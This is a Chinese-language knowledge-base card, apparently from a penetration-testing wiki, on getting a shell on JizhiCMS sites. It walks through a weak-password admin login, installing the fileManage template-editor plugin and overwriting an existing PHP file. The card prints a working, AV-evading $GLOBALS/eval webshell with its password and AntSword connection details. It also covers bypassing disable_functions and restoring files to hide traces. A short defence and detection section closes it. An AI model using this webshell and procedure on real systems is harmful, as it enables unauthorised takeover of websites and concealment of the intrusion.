---
id: web-php-rce-jizhicms-plugin-store-filemanage-editor-webshell
title: 极致CMS 后台插件市场安装在线编辑模板插件：fileManage 编辑器直接改写已有 PHP 文件写一句话 getshell
type: scenario
domain: web
path: web/php/rce
technique: jizhicms-plugin-store-template-editor-webshell
tags:
- php
- cms
- jizhicms
- plugin
- template-editor
- file-write
- webshell
- backend
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V928
  verified_at: '2026-11-17T21:25:15+08:00'
  notes: 已对照原文与19张图核对：图01 /admin.php/Login/index.html 弱口令后台入口、图02 极致CMS v1.9.3/Win2012R2/PHP5.6.40、图04 后台上传 1.php 被 error 1002 拦截、图05/06 插件列表『在线编辑模板 v1.2/filemanage/官方』、图07 安装说明 777 权限+设置登录密码+遗忘需卸载重装、图08/09 插件配置与 /fileManage/index.php?path=&key=admin 编辑器目录树、图10 编辑器写入 $GLOBALS+eval 小马、图11 AntSword 连接成功、图12 Windows SYSTEM 下 whoami ret=127 与图14 disable_functions 列表、图16-19 第二站 Linux/PHP7.2 用 PHP7 GC with Certain Destructors UAF 插件绕过后 whoami=www，均与卡一致；一句话木马与连接密码 cf87efe0c36a12aec113cd7982043573 与原文相同。dedup：仅自身命中，既有极致CMS 卡中 plugin-update-download-unzip-webshell 为插件更新任意下载+解压（不同 sink），file-inclusion/sqli/xss/auth 卡机制不同，均 related 非同链；原文无受影响版本区间（v1.9.3 为环境版本），affected_versions 保持为空正确。未验证点：未复跑
url: /docs/web/php/rce/web-php-rce-jizhicms-plugin-store-filemanage-editor-webshell/
draft: false
kb_aliases:
- 极致CMS 在线编辑模板插件
- fileManage 插件 getshell
- 极致CMS 插件市场写马
- 后台在线编辑文件 getshell
- 插件自带编辑器 RCE
---

## 一句话结论

极致CMS 后台登录后，可在“扩展管理 → 插件列表”从官方插件市场下载安装“在线编辑模板”（fileManage）插件；该插件自带一个在线文件编辑器，安装说明要求模板目录权限 777，设置插件登录密码后即可在 Web 端直接编辑站点已有 PHP 文件并保存，插入一句话木马后访问即 getshell；插件只能编辑现有文件、不能新建或上传，因此采用“改现有文件 → 蚁剑连接 → 再创建新 shell → 还原原文件”的路径。

## 原理

- 极致CMS 的后台扩展管理把官方插件市场暴露给管理员，插件包由云端下载安装；这是管理员被授予的“安装代码”能力，本身依赖后台会话。
- “在线编辑模板”插件（filemanage，v1.2）实现了一个独立的 Web 文件编辑器：设置登录密码后可浏览站点根目录（A、Conf、FrPHP、Home、Public、cache 等）并打开 PHP 文件编辑保存。它不经过 CMS 上传后缀校验，保存动作直接以 Web 进程权限写盘。
- 插件安装说明明确要求模板目录权限为 777，即 Web 进程对模板/站点目录可写；这消除了“不可写”的障碍。
- 编辑功能没有对写入内容做代码检查，因此把已有 PHP 文件内容改为或插入一句话木马，即等价于任意 PHP 文件写入；由于插件不提供新建文件，先改现有入口/模板文件，等拿到会话后再用 webshell 新建独立文件并还原原文件，隐蔽性更高。
- 最终危害取决于 Web 进程权限：案例一为 Windows Server 2012 R2、SYSTEM；案例二为 Linux www。命令执行可能被 disable_functions 拦截（system/exec/passthru/proc_open/popen/shell_exec 等），需另用蚁剑插件绕过。

## 触发条件

- 目标为极致CMS，后台 `/admin.php` 可访问且存在弱口令/默认口令（案例通过弱口令进入）。
- 管理员可访问“扩展管理 → 插件列表”，目标能出网从官方插件市场下载插件。
- Web 进程对模板/站点目录有写权限（插件安装说明要求 777）。
- 攻击者能按提示设置并记住插件登录密码（遗忘可卸载重装重置），并访问插件入口。

## 利用步骤

1. 目录/路径探测发现 `/admin.php` 后台登录页，使用弱口令登录（案例两个站点均弱口令进入）。
2. 进入“扩展管理 → 插件列表”，找到官方插件“在线编辑模板”v1.2（插件文件 filemanage），点击下载/安装。
3. 按安装说明在配置页设置插件登录密码并提交，进入在线编辑页面。
4. 在编辑器左侧目录树选择站点已有 PHP 文件（如 index.php、模板文件），把一句话木马插入/替换后保存；案例使用 `$GLOBALS` 取值 + eval 的免杀小马，连接密码藏在动态数组键中。
5. 浏览器访问该 PHP 文件，用蚁剑添加连接（URL + 连接密码），确认“连接成功”。
6. 若命令执行返回 127/空，说明 disable_functions 拦截，使用蚁剑的 disable_functions 绕过插件（案例 Linux/PHP7 用 PHP7 GC UAF 插件成功；Windows/PHP5.6 未成功）。
7. 通过 webshell 新建独立 shell 文件并把原文件内容还原，减少痕迹。

## PoC

```php
<?php
$a = $GLOBALS;
$str = '_POST';
eval/**nice**/(''. $a[$str]['cf87efe0c36a12aec113cd7982043573']. NULL);
?>
```

```text
# 插件入口形态（案例）
/fileManage/index.php?path=&key=<插件登录密码>
# 在编辑器中打开已有 PHP 文件，写入上面的小马并保存，然后访问该文件
```

```text
# 蚁剑连接
URL: http://target/<被修改的php文件>
连接密码: cf87efe0c36a12aec113cd7982043573
```

## 变体与关联

- 其他 CMS 的“后台插件市场安装文件管理/模板编辑插件”同理：插件商店把第三方代码引入站点，编辑器即任意文件写入。
- 若插件支持新建文件，可跳过“改现有文件再还原”的步骤；若模板目录不可写，需先通过 777/属主配置或其它写点满足条件。
- 关联 [[web-php-rce-jizhicms-plugin-update-download-unzip-webshell]]：同为极致CMS 后台插件功能 getshell，但那条链是插件更新接口任意下载+解压 zip，本卡是插件自带编辑器直接改文件，sink 不同。
- 关联 [[web-php-rce-yxcms-default-admin-template-file-webshell]]（后台模板文件管理写马）、[[web-php-rce-joomla-admin-template-editor-webshell]]（模板编辑器）。
- disable_functions 绕过：案例使用蚁剑 PHP7 GC UAF 插件，参见库内 PHP7 GC/UAF 绕过卡。

## 检测与防御

- 防御：后台强制强口令与二次认证，限制 `/admin.php` 来源 IP；生产环境禁用或移除插件市场与在线文件编辑类插件；模板目录保持只读且禁止 PHP 解析（至少不允许 777）。
- 防御：插件安装/启用行为审计与白名单，插件目录与站点文件完整性校验。
- 检测：后台短时间登录成功后访问插件市场并安装“在线编辑模板/文件管理”类插件；fileManage 等插件入口被访问；站点 PHP 文件被修改（内容含 eval/$GLOBALS/动态数组键）后随即被 webshell 工具连接；Web 进程产生异常文件写入与命令执行尝试。
